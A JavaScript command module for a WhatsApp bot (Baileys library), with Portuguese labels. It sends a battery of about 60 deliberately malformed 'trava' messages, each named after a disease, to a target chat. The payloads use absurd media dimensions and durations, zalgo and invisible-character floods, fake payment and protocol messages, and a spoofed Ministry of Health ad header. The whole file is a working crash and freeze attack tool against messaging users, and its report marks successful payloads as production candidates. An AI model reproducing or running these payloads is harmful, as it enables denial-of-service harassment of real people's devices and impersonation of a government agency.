import { execFile } from "node:child_process";
import { randomBytes } from "node:crypto";
import fs from "node:fs/promises";
import path from "node:path";
import { promisify } from "node:util";
import { deflateSync } from "node:zlib";
import { PREFIX, TEMP_DIR } from "../../config.js";
import { DangerError, WarningError } from "../../errors/index.js";

const execFileAsync = promisify(execFile);

const BIG = 4_294_967_295;
const DELAY = 1200;
const ZALGO = 8;

const GLITCH = "𖤐⃟𝆺𝅥⃝🩸⛧☠︎☣︎⸸𓂀𓆩𖣘𓆪༒︎▓▒░";
const SPAM = "~.*@45*.🚀.*@8401*.🚀.*@5616*.~~.";
const WALL_UNIT = `${"\u200E".repeat(20)}${"\u200B".repeat(3)}\u2060\uFEFF\n`;

const MARKS = [[0x0300,0x036f],[0x0483,0x0489],[0x1ab0,0x1aff],[0x1dc0,0x1dff],[0x20d0,0x20ff],[0xfe20,0xfe2f]];
const mark = () => { const [a,b] = MARKS[Math.floor(Math.random()*MARKS.length)]; return String.fromCodePoint(a + Math.floor(Math.random()*(b-a+1))); };
const zalgo = (t, i = ZALGO) => [...t].map((c) => (c === " " ? c : c + mark().repeat(i))).join("");
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const wall = (n) => WALL_UNIT.repeat(n);
const key = () => ({ id: `3EB0${randomBytes(6).toString("hex").toUpperCase()}`, remoteJid: "", fromMe: true });

const CRC = (() => { const t = new Int32Array(256); for (let n=0;n<256;n++){let c=n;for(let k=0;k<8;k++)c=c&1?0xedb88320^(c>>>1):c>>>1;t[n]=c;} return t; })();
const crc32 = (b) => { let c=-1; for (let i=0;i<b.length;i++) c = CRC[(c^b[i])&0xff]^(c>>>8); return (c^-1)>>>0; };
const chunk = (t,d) => { const l=Buffer.alloc(4); l.writeUInt32BE(d.length); const b=Buffer.concat([Buffer.from(t,"latin1"),d]); const c=Buffer.alloc(4); c.writeUInt32BE(crc32(b)); return Buffer.concat([l,b,c]); };

const makePng = (s = 8) => {
  const h = Buffer.alloc(13); h.writeUInt32BE(s,0); h.writeUInt32BE(s,4); h[8]=8; h[9]=2;
  const raw = Buffer.alloc(s*(s*3+1));
  for (let y=0;y<s;y++){ const r=y*(s*3+1); for (let x=0;x<s;x++){ const o=r+1+x*3; raw[o]=0x1a; raw[o+1]=0x0f; raw[o+2]=0x0f; } }
  return Buffer.concat([Buffer.from([0x89,0x50,0x4e,0x47,0x0d,0x0a,0x1a,0x0a]), chunk("IHDR",h), chunk("IDAT",deflateSync(raw)), chunk("IEND",Buffer.alloc(0))]);
};

const makePdf = () => Buffer.from(`%PDF-1.4
1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj
2 0 obj<</Type/Pages/Count 1/Kids[3 0 R]>>endobj
3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]>>endobj
trailer<</Root 1 0 R>>
%%EOF`, "latin1");

const cached = async (file, args) => {
  const p = path.join(TEMP_DIR, file);
  try { await fs.access(p); } catch { await execFileAsync("ffmpeg", ["-y", ...args, p], { timeout: 90_000 }); }
  return fs.readFile(p);
};
const silence = () => cached("peste-s.m4a", ["-f","lavfi","-i","anullsrc=r=44100:cl=mono","-t","1","-c:a","aac","-b:a","24k"]);
const round = () => cached("peste-r.mp4", ["-f","lavfi","-i","color=c=0x0f0f0f:s=240x240:d=1","-c:v","libx264","-preset","veryfast","-pix_fmt","yuv420p","-movflags","+faststart"]);

const money = () => ({ value: BIG, offset: 100, currencyCode: "BRL" });

const load = async () => {
  const mod = await import("baileys").catch(() => null);
  const root = mod?.default ?? mod;
  if (!root?.generateWAMessage || !root?.generateWAMessageFromContent) throw new Error("Baileys incompatível");
  const proto = (await import("baileys/WAProto/index.js").catch(() => null))?.proto;
  const has = (f) => !!proto?.Message?.fields && Object.prototype.hasOwnProperty.call(proto.Message.fields, f);
  return { ...root, has };
};

const TIPOS = [
  { disease: "VARÍOLA", need: "imageMessage", note: "imagem 1 x 4.294.967.295 px", run: async (c) => c.media({ image: c.png }, (m) => { m.imageMessage.width = 1; m.imageMessage.height = BIG; m.imageMessage.caption = zalgo("VARÍOLA"); m.imageMessage.contextInfo = c.header; }) },
  { disease: "CÓLERA", need: "instantImageMessage", note: "instantImageMessage com dimensão absurda", run: async (c) => c.media({ image: c.png }, (m) => { m.instantImageMessage = m.imageMessage; delete m.imageMessage; m.instantImageMessage.width = 1; m.instantImageMessage.height = BIG; m.instantImageMessage.contextInfo = c.header; }) },
  { disease: "PESTE BUBÔNICA", need: "ptvMessage", note: "nota de vídeo com 136 anos", run: async (c) => c.media({ video: await round() }, (m) => { m.ptvMessage = m.videoMessage; delete m.videoMessage; m.ptvMessage.seconds = BIG; m.ptvMessage.contextInfo = c.header; }) },
  { disease: "TÉTANO", need: "audioMessage", note: "nota de voz com 136 anos", run: async (c) => c.media({ audio: await silence(), ptt: true, mimetype: "audio/mp4" }, (m) => { m.audioMessage.seconds = BIG; m.audioMessage.ptt = true; m.audioMessage.contextInfo = c.header; }) },
  { disease: "RAIVA", need: "documentMessage", note: "PDF com 4.294.967.295 páginas", run: async (c) => c.media({ document: makePdf(), mimetype: "application/pdf", fileName: "LAUDO.pdf" }, (m) => { m.documentMessage.pageCount = BIG; m.documentMessage.contextInfo = c.header; }) },
  { disease: "EBOLA", need: "albumMessage", note: "álbum esperando 4 bilhões de mídias", run: async (c) => { const a = await c.raw({ albumMessage: { expectedImageCount: BIG, expectedVideoCount: 1, contextInfo: c.header } }); await sleep(500); await c.media({ image: c.png, albumParentKey: a.key }, (m) => { m.imageMessage.width = 1; m.imageMessage.height = BIG; }); } },
  { disease: "ANTRAZ", need: "interactiveMessage", note: "fluxo nativo com localização + 3 botões", run: async (c) => { const b = (n, p) => ({ name: n, buttonParamsJson: JSON.stringify(p) }); await c.raw({ interactiveMessage: { header: { title: zalgo("FOCO"), subtitle: GLITCH, hasMediaAttachment: true, locationMessage: { degreesLatitude: c.lat, degreesLongitude: c.lng, name: zalgo("ZONA VERMELHA", 24), address: zalgo(SPAM.repeat(3)) } }, body: { text: `${zalgo("O APP NAO ESTA RESPONDENDO")}\n${wall(20)}${GLITCH.repeat(20)}` }, footer: { text: GLITCH }, nativeFlowMessage: { messageParamsJson: "{}", messageVersion: 1, buttons: [b("quick_reply", { display_text: zalgo("CONTRAIR", 18), id: GLITCH }), b("cta_url", { display_text: zalgo("UTI", 18), url: "https://www.gov.br/saude" }), b("cta_copy", { display_text: zalgo("TESTAR", 18), copy_code: GLITCH })] }, contextInfo: c.header } }); } },
  { disease: "TUBERCULOSE", need: "pollCreationMessageV3", note: "enquete com 30 opções e seleção impossível", run: async (c) => c.raw({ pollCreationMessageV3: { name: zalgo("INFECTADO?"), options: Array.from({ length: 30 }, (_, i) => ({ optionName: `${i + 1}. ${zalgo("cepa")}` })), selectableOptionsCount: BIG, contextInfo: c.header } }) },
  { disease: "MALÁRIA", need: "callLogMessage", note: "chamada de 136 anos", run: async (c) => c.raw({ callLogMessage: { isVideo: false, callOutcome: 1, durationSecs: BIG, callType: 1, callId: `C${randomBytes(5).toString("hex")}`, contextInfo: c.header } }) },
  { disease: "HANSENÍASE", need: "scheduledCallCreationMessage", note: "chamada agendada para 136 anos", run: async (c) => c.raw({ scheduledCallCreationMessage: { scheduledTimestampMs: Date.now() + BIG * 1000, callType: 2, title: zalgo("UTI LOTADA"), contextInfo: c.header } }) },
  { disease: "DIFTERIA", need: "musicMessage", note: "música com letra e wordOffsets", run: async (c) => c.raw({ musicMessage: { embeddedMusic: { musicContentMediaId: "1594709651870049", songId: "1201970084729695", author: "XIC", title: zalgo("CEPA BOT-19"), musicSongStartTimeInMs: 14500000000, isExplicit: true }, lyrics: { lines: Array.from({ length: 40 }, (_, i) => ({ startTimeInMs: i * 3000, endTimeInMs: i * 3000 + 2900, text: zalgo(`linha ${i}`), wordOffsets: [] })) }, contextInfo: c.header } }) },
  { disease: "SARAMPO", need: "messageHistoryBundle", note: "card de histórico absurdo", run: async (c) => c.raw({ messageHistoryBundle: { mimetype: "application/octet-stream", fileSha256: randomBytes(32), mediaKey: randomBytes(32), directPath: "/x", mediaKeyTimestamp: Math.floor(Date.now() / 1000), messageHistoryMetadata: { historyReceivers: [c.remoteJid], messageCount: BIG, oldestMessageTimestampInWindow: 1, includesChatTheme: true }, contextInfo: c.header } }) },
  { disease: "POLIOMIELITE", need: "conditionalRevealMessage", note: "revelação condicional", run: async (c) => c.raw({ conditionalRevealMessage: { encPayload: randomBytes(64), encIv: randomBytes(16), conditionalRevealMessageType: 1, revealKeyId: GLITCH.repeat(4) } }) },
  { disease: "FEBRE AMARELA", need: "eventInviteMessage", note: "convite de evento com RSVP", run: async (c) => c.raw({ eventInviteMessage: { eventId: `E${randomBytes(5).toString("hex")}`, eventTitle: zalgo("MANUTENCAO"), caption: zalgo("o chat sera reiniciado"), startTime: Math.floor(Date.now() / 1000), endTime: Math.floor(Date.now() / 1000) + BIG, status: 1, locationName: zalgo("ZONA VERMELHA"), contextInfo: c.header } }) },
  { disease: "DENGUE HEMORRÁGICA", need: "extendedTextMessage", note: "token único de mil marcas", run: async (c) => c.raw({ extendedTextMessage: { text: `${zalgo("CARGAVIRALINFINITASEMVOLTAPARABARRA".repeat(3), 22)}\n${wall(40)}${GLITCH.repeat(20)}`, contextInfo: c.header } }) },
  { disease: "TIFO", need: "buttonsMessage", note: "buttonsMessage legado", run: async (c) => c.raw({ buttonsMessage: { headerType: 1, contentText: zalgo("TESTE LEGADO"), footerText: GLITCH, buttons: [{ buttonId: "l1", buttonText: { displayText: zalgo("LEGADO", 20) }, type: 1 }], contextInfo: c.header } }) },
  { disease: "SALMONELA", need: "listMessage", note: "listMessage legado", run: async (c) => c.raw({ listMessage: { title: zalgo("LISTA LEGADA"), description: zalgo("render"), buttonText: "ABRIR", listType: 1, sections: [{ title: "S", rows: [{ rowId: "r1", title: zalgo("LINHA"), description: zalgo("desc") }] }], contextInfo: c.header } }) },
  { disease: "BOTULISMO", need: "templateMessage", note: "template hidratado legado", run: async (c) => c.raw({ templateMessage: { hydratedTemplate: { hydratedTitleText: zalgo("ERRO 0x19"), hydratedContentText: zalgo("falha de cache"), hydratedFooterText: "BOT-19", hydratedButtons: [{ urlButton: { displayText: zalgo("VER"), url: "https://www.gov.br/saude" } }], templateId: "peste" } } }) },
  { disease: "GANGRENA", need: "stickerMessage", note: "sticker com dimensão absurda", run: async (c) => { const sharp = (await import("sharp").catch(() => null))?.default; if (!sharp) throw new Error("sharp indisponível"); const w = await sharp({ create: { width: 8, height: 8, channels: 4, background: { r: 26, g: 15, b: 15, alpha: 1 } } }).webp().toBuffer(); await c.media({ sticker: w }, (m) => { m.stickerMessage.width = 1; m.stickerMessage.height = BIG; }); } },
  { disease: "SEPTICEMIA", need: "requestLocationMessage", note: "pedido de localização", run: async (c) => c.raw({ requestLocationMessage: { contextInfo: c.header } }) },
];

const DIFERENCIADAS = [
  { disease: "CARBÚNCULO", need: "locationMessage", note: "coordenadas fora do intervalo", run: async (c) => c.raw({ locationMessage: { degreesLatitude: 9999, degreesLongitude: 9999, name: zalgo("FORA DO MAPA", 30), address: zalgo(SPAM.repeat(4)), contextInfo: c.header } }) },
  { disease: "LEPTOSPIROSE", need: "contactMessage", note: "vCard com 400 telefones", run: async (c) => { const tel = Array.from({ length: 400 }, (_, i) => `TEL;type=CELL;type=VOICE;waid=55119${String(i).padStart(7, "0")}:+55 11 9${String(i).padStart(7, "0")}`).join("\n"); await c.raw({ contactMessage: { displayName: zalgo("CONTATO INFECTADO", 10), vcard: `BEGIN:VCARD\nVERSION:3.0\nFN:INFECTADO\n${tel}\nEND:VCARD`, contextInfo: c.header } }); } },
  { disease: "BRUCELOSE", need: "contactsArrayMessage", note: "60 contatos em um cartão", run: async (c) => c.raw({ contactsArrayMessage: { displayName: zalgo("REBANHO", 10), contacts: Array.from({ length: 60 }, (_, i) => ({ displayName: zalgo(`boi ${i}`), vcard: `BEGIN:VCARD\nVERSION:3.0\nFN:boi${i}\nTEL;type=CELL;waid=55119${String(i).padStart(7, "0")}:+55119${String(i).padStart(7, "0")}\nEND:VCARD` })), contextInfo: c.header } }) },
  { disease: "TULAREMIA", need: "viewOnceMessage", note: "imagem bomba dentro de viewOnce", run: async (c) => c.media({ image: c.png }, (m) => { const i = m.imageMessage; delete m.imageMessage; i.width = 1; i.height = BIG; m.viewOnceMessage = { message: { imageMessage: i } }; }) },
  { disease: "MELIOIDOSE", need: "ephemeralMessage", note: "imagem bomba em mensagem efêmera", run: async (c) => c.media({ image: c.png }, (m) => { const i = m.imageMessage; delete m.imageMessage; i.width = 1; i.height = BIG; i.contextInfo = { expiration: 86400 * 365 }; m.ephemeralMessage = { message: { imageMessage: i } }; }) },
  { disease: "ORNITOSE", need: "stickerMessage", note: "sticker marcado como animado sendo estático", run: async (c) => { const sharp = (await import("sharp").catch(() => null))?.default; if (!sharp) throw new Error("sharp indisponível"); const w = await sharp({ create: { width: 8, height: 8, channels: 4, background: { r: 26, g: 15, b: 15, alpha: 1 } } }).webp().toBuffer(); await c.media({ sticker: w, isAnimated: true }, (m) => { m.stickerMessage.isAnimated = true; }); } },
  { disease: "PSITACOSE", need: "audioMessage", note: "ptt com mimetype de música", run: async (c) => c.media({ audio: await silence(), ptt: true, mimetype: "audio/mpeg" }, (m) => { m.audioMessage.ptt = true; m.audioMessage.seconds = BIG; }) },
  { disease: "FEBRE TIFOIDE", need: "documentMessage", note: "PDF disfarçado de vídeo", run: async (c) => c.media({ document: makePdf(), mimetype: "video/mp4", fileName: "falso.mp4" }, (m) => { m.documentMessage.pageCount = BIG; }) },
  { disease: "ESQUISTOSSOMOSE", need: "imageMessage", note: "PNG disfarçado de GIF", run: async (c) => c.media({ image: c.png, mimetype: "image/gif" }, (m) => { m.imageMessage.width = 1; m.imageMessage.height = BIG; }) },
  { disease: "FILARIOSE", need: "imageMessage", note: "legenda de 1.200 caracteres", run: async (c) => c.media({ image: c.png, caption: zalgo(SPAM.repeat(30), 4) }, (m) => { m.imageMessage.width = 1; m.imageMessage.height = BIG; }) },
  { disease: "LEISHMANIOSE", need: "pollResultSnapshotMessage", note: "resultado de enquete com votos absurdos", run: async (c) => c.raw({ pollResultSnapshotMessage: { name: zalgo("RESULTADO"), pollVotes: Array.from({ length: 30 }, (_, i) => ({ optionName: zalgo(`opcao ${i}`), optionVoteCount: BIG })), pollType: 0, contextInfo: c.header } }) },
  { disease: "TRIPANOSSOMÍASE", need: "paymentReminderMessage", note: "cobrança recorrente absurda", run: async (c) => c.raw({ paymentReminderMessage: { reminderId: randomBytes(6).toString("hex"), instanceId: randomBytes(6).toString("hex"), description: zalgo("TRATAMENTO VITALICIO"), frequency: 1, status: 1, payeeJid: c.userJid, payerJid: c.remoteJid, amount: money() } }) },
  { disease: "CHAGAS", need: "splitPaymentMessage", note: "rateio com 40 participantes", run: async (c) => c.raw({ splitPaymentMessage: { splitId: randomBytes(6).toString("hex"), totalAmount: money(), description: zalgo("RATEIO DA UTI"), requesterJid: c.userJid, participants: Array.from({ length: 40 }, () => ({ jid: c.remoteJid, amount: money(), status: 0 })), createdAtMs: Date.now(), contextInfo: c.header } }) },
  { disease: "CRIPTOCOCOSE", need: "AIRichResponseMessage", note: "resposta rica com 20 submensagens", run: async (c) => c.raw({ AIRichResponseMessage: { messageType: 1, submessages: Array.from({ length: 20 }, () => ({ messageType: 1 })), contextInfo: c.header } }) },
  { disease: "HISTOPLASMOSE", need: "protocolMessage", note: "revoke de key inexistente", run: async (c) => c.raw({ protocolMessage: { key: { ...key(), remoteJid: c.remoteJid }, type: 0 } }) },
  { disease: "COCCIDIOIDOMICOSE", need: "protocolMessage", note: "efêmero configurado para 136 anos", run: async (c) => c.raw({ protocolMessage: { type: 3, ephemeralExpiration: BIG } }) },
  { disease: "ASPERGILOSE", need: "pinInChatMessage", note: "fixar key inexistente", run: async (c) => c.raw({ pinInChatMessage: { key: { ...key(), remoteJid: c.remoteJid }, type: 1, senderTimestampMs: Date.now() } }) },
  { disease: "MUCORMICOSE", need: "groupInviteMessage", note: "convite de grupo com expiração absurda", run: async (c) => c.raw({ groupInviteMessage: { groupJid: c.remoteJid, inviteCode: randomBytes(8).toString("hex"), inviteExpiration: BIG, groupName: zalgo("GRUPO INFECTADO"), caption: zalgo(SPAM.repeat(3)), contextInfo: c.header } }) },
  { disease: "NECROSE", need: "interactiveResponseMessage", note: "resposta nativa órfã", run: async (c) => c.raw({ interactiveResponseMessage: { body: { text: zalgo("RESPOSTA ORFA") }, nativeFlowResponseMessage: { name: "quick_reply", paramsJson: "{}", version: 1 } } }) },
  { disease: "ESCARLATINA", need: "buttonsResponseMessage", note: "resposta de botão legado órfã", run: async (c) => c.raw({ buttonsResponseMessage: { selectedButtonId: GLITCH, selectedDisplayText: zalgo("ORFA"), type: 1, contextInfo: c.header } }) },
  { disease: "COQUELUCHE", need: "listResponseMessage", note: "resposta de lista órfã", run: async (c) => c.raw({ listResponseMessage: { title: zalgo("ORFA"), listType: 1, singleSelectReply: { selectedRowId: "x" }, contextInfo: c.header } }) },
  { disease: "RUBÉOLA", need: "templateButtonReplyMessage", note: "resposta de template órfã", run: async (c) => c.raw({ templateButtonReplyMessage: { selectedId: "x", selectedDisplayText: zalgo("ORFA"), contextInfo: c.header } }) },
  { disease: "CACHUMBA", need: "extendedTextMessage", note: "stub CIPHERTEXT sem conteúdo", run: async (c) => c.raw({}, null, (m) => { m.messageStubType = 2; m.messageStubParameters = ["peste"]; }) },
  { disease: "VARICELA", need: "documentWithCaptionMessage", note: "documento embrulhado", run: async (c) => c.media({ document: makePdf(), mimetype: "application/pdf", fileName: "x.pdf" }, (m) => { const d = m.documentMessage; delete m.documentMessage; d.pageCount = BIG; m.documentWithCaptionMessage = { message: { documentMessage: d } }; }) },
  { disease: "HERPES ZOSTER", need: "deviceSentMessage", note: "mensagem de dispositivo embrulhada", run: async (c) => c.media({ image: c.png }, (m) => { const i = m.imageMessage; delete m.imageMessage; i.width = 1; i.height = BIG; m.deviceSentMessage = { destinationJid: c.remoteJid, message: { imageMessage: i } }; }) },
  { disease: "MONONUCLEOSE", need: "historySyncNotification", note: "sync de histórico falso", run: async (c) => c.raw({ historySyncNotification: { fileSha256: randomBytes(32), fileLength: BIG, syncType: 2, chunkOrder: 1, progress: 100 } }) },
  { disease: "HEPATITE", need: "groupStatusMessageV2", note: "status de grupo", run: async (c) => c.raw({ groupStatusMessageV2: { message: { conversation: zalgo("STATUS DE GRUPO") } } }) },
  { disease: "CIRROSE", need: "statusNotificationMessage", note: "notificação de status com keys falsas", run: async (c) => c.raw({ statusNotificationMessage: { responseMessageKey: { ...key(), remoteJid: "status@broadcast" }, originalMessageKey: { ...key(), remoteJid: "status@broadcast" }, type: 2 } }) },
  { disease: "NEFRITE", need: "questionMessage", note: "pergunta (FutureProof)", run: async (c) => c.raw({ questionMessage: { message: { conversation: zalgo("QUAL A CEPA?") } } }) },
  { disease: "ENCEFALITE", need: "messageHistoryNotice", note: "aviso de histórico com metadata absurda", run: async (c) => c.raw({ messageHistoryNotice: { messageHistoryMetadata: { historyReceivers: [c.remoteJid], messageCount: BIG, oldestMessageTimestampInWindow: 1 } } }) },
  { disease: "MIELITE", need: "newsletterAdminInviteMessage", note: "convite de canal", run: async (c) => c.raw({ newsletterAdminInviteMessage: { newsletterJid: "120363000000000000@newsletter", newsletterName: zalgo("CANAL INFECTADO"), caption: zalgo(SPAM.repeat(3)), inviteExpiration: BIG } }) },
  { disease: "MENINGITE", need: "viewOnceMessageV2Extension", note: "viewOnce v2 estendido", run: async (c) => c.raw({ viewOnceMessageV2Extension: { message: { conversation: zalgo("VER UMA VEZ") } } }) },
  { disease: "ANQUILOSTOMÍASE", need: "extendedTextMessage", note: "reação com texto gigante", run: async (c) => c.raw({ reactionMessage: { text: GLITCH.repeat(12), key: { ...key(), remoteJid: c.remoteJid } } }) },
  { disease: "TENÍASE", need: "orderMessage", note: "pedido com 4 bilhões de itens", run: async (c) => c.raw({ orderMessage: { orderId: randomBytes(5).toString("hex"), itemCount: BIG, status: 1, surface: 1, message: zalgo("TRATAMENTO"), orderTitle: zalgo("COBRANCA"), sellerJid: c.userJid, totalAmount1000: BIG * 1000, totalCurrencyCode: "BRL", messageVersion: 2, contextInfo: c.header } }) },
  { disease: "CISTICERCOSE", need: "botMessage", note: "card de bot", run: async (c) => c.raw({ botMessage: { message: zalgo("NAO PROCESSADO"), messageId: randomBytes(6).toString("hex"), senderId: c.userJid, chatId: c.remoteJid, type: 1, contextInfo: c.header } }) },
  { disease: "HIDATIDOSE", need: "botTaskMessage", note: "tarefa de bot (FutureProof)", run: async (c) => c.raw({ botTaskMessage: { message: { conversation: zalgo("TAREFA") } } }) },
  { disease: "EQUINOCOCOSE", need: "botForwardedMessage", note: "bot encaminhado (FutureProof)", run: async (c) => c.raw({ botForwardedMessage: { message: { conversation: zalgo("ENCAMINHADO") } } }) },
  { disease: "TOXOPLASMOSE", need: "vpcRequestMessage", note: "requisição vpc", run: async (c) => c.raw({ vpcRequestMessage: { payloadSchemaVersion: 1, requestId: randomBytes(6).toString("hex"), scopeHint: 3 } }) },
  { disease: "FEBRE MACULOSA", need: "requestPhoneNumberMessage", note: "pedido de telefone", run: async (c) => c.raw({ requestPhoneNumberMessage: {} }) },
  { disease: "HANTAVÍRUS", need: "sharePhoneNumber", note: "compartilhar telefone", run: async (c) => c.raw({ sharePhoneNumber: {} }) },
  { disease: "ARENAVÍRUS", need: "commentMessage", note: "comentário em mensagem", run: async (c) => c.raw({ commentMessage: { message: { conversation: zalgo("COMENTARIO") }, targetMessageKey: { ...key(), remoteJid: c.remoteJid } } }) },
];

export default {
  name: "Peste",
  description: "Bateria de travas isoladas por doença, com relatório final.",
  commands: ["peste", "travas"],
  usage: `${PREFIX}peste [doenca...]`,

  handle: async ({ remoteJid, socket, args, sendReply }) => {
    const baileys = await load().catch((e) => { throw new DangerError(e.message); });

    const todas = [
      ...TIPOS.map((v) => ({ ...v, grupo: "TIPO" })),
      ...DIFERENCIADAS.map((v) => ({ ...v, grupo: "DIFERENCIADA" })),
    ];

    const filtro = args.map((a) => a.toLowerCase().replace(/-/g, " "));
    const lista = filtro.length
      ? todas.filter((v) => filtro.some((f) => v.disease.toLowerCase().includes(f) || f.startsWith(v.disease.toLowerCase().slice(0, 5))))
      : todas;

    if (!lista.length) throw new WarningError(`Nada encontrado. Ex: ${PREFIX}peste raiva chagas`);

    const userJid = socket.user?.id;
    const header = { isForwarded: true, forwardingScore: 999, stanzaId: key().id, participant: userJid, remoteJid, externalAdReply: { title: "MINISTERIO DA SAUDE", body: "bateria de travas", sourceUrl: "https://www.gov.br/saude", mediaType: 1, showAdAttribution: true } };

    const raw = async (content, mutate, after) => {
      const m = baileys.generateWAMessageFromContent(remoteJid, content, { userJid });
      m.message.messageContextInfo = { ...(m.message.messageContextInfo || {}), messageSecret: randomBytes(32) };
      mutate?.(m.message);
      after?.(m);
      await socket.relayMessage(remoteJid, m.message, { messageId: m.key.id });
      return m;
    };

    const media = async (content, mutate) => {
      const m = await baileys.generateWAMessage(remoteJid, content, { userJid, upload: socket });
      mutate?.(m.message);
      await socket.relayMessage(remoteJid, m.message, { messageId: m.key.id });
      return m;
    };

    const ctx = { raw, media, header, png: makePng(), lat: -23.5505199, lng: -46.6333025, remoteJid, userJid };

    await sendReply(`🧫 ${lista.length} cepa(s) na fila. Não feche o chat.`);

    const results = [];

    for (const v of lista) {
      if (!baileys.has(v.need)) { results.push({ ...v, s: "skip", r: `campo ${v.need} ausente` }); continue; }
      try { await v.run(ctx); results.push({ ...v, s: "ok" }); }
      catch (e) { results.push({ ...v, s: "fail", r: String(e?.message || e).slice(0, 80) }); }
      await sleep(DELAY);
    }

    const icone = { ok: "✅", fail: "❌", skip: "⚠️" };
    const contar = (s, g) => results.filter((r) => r.s === s && (!g || r.grupo === g)).length;
    const bloco = (g) => results.filter((r) => r.grupo === g).map((r) => `${icone[r.s]} ${r.disease} — ${r.r || r.note}`);

    await sendReply([
      "☣︎  𝐑𝐄𝐋𝐀𝐓𝐎𝐑𝐈𝐎   𝐃𝐄   𝐂𝐄𝐏𝐀𝐒  ☣︎",
      "",
      `✅ ${contar("ok")}  ❌ ${contar("fail")}  ⚠️ ${contar("skip")}`,
      "",
      `— TIPO (${contar("ok", "TIPO")}/${contar("ok", "TIPO") + contar("fail", "TIPO") + contar("skip", "TIPO")})`,
      ...bloco("TIPO"),
      "",
      `— DIFERENCIADA (${contar("ok", "DIFERENCIADA")}/${contar("ok", "DIFERENCIADA") + contar("fail", "DIFERENCIADA") + contar("skip", "DIFERENCIADA")})`,
      ...bloco("DIFERENCIADA"),
      "",
      "⚠️ campo fora do proto · ✅ = candidato a produção",
    ].join("\n"));
  },
};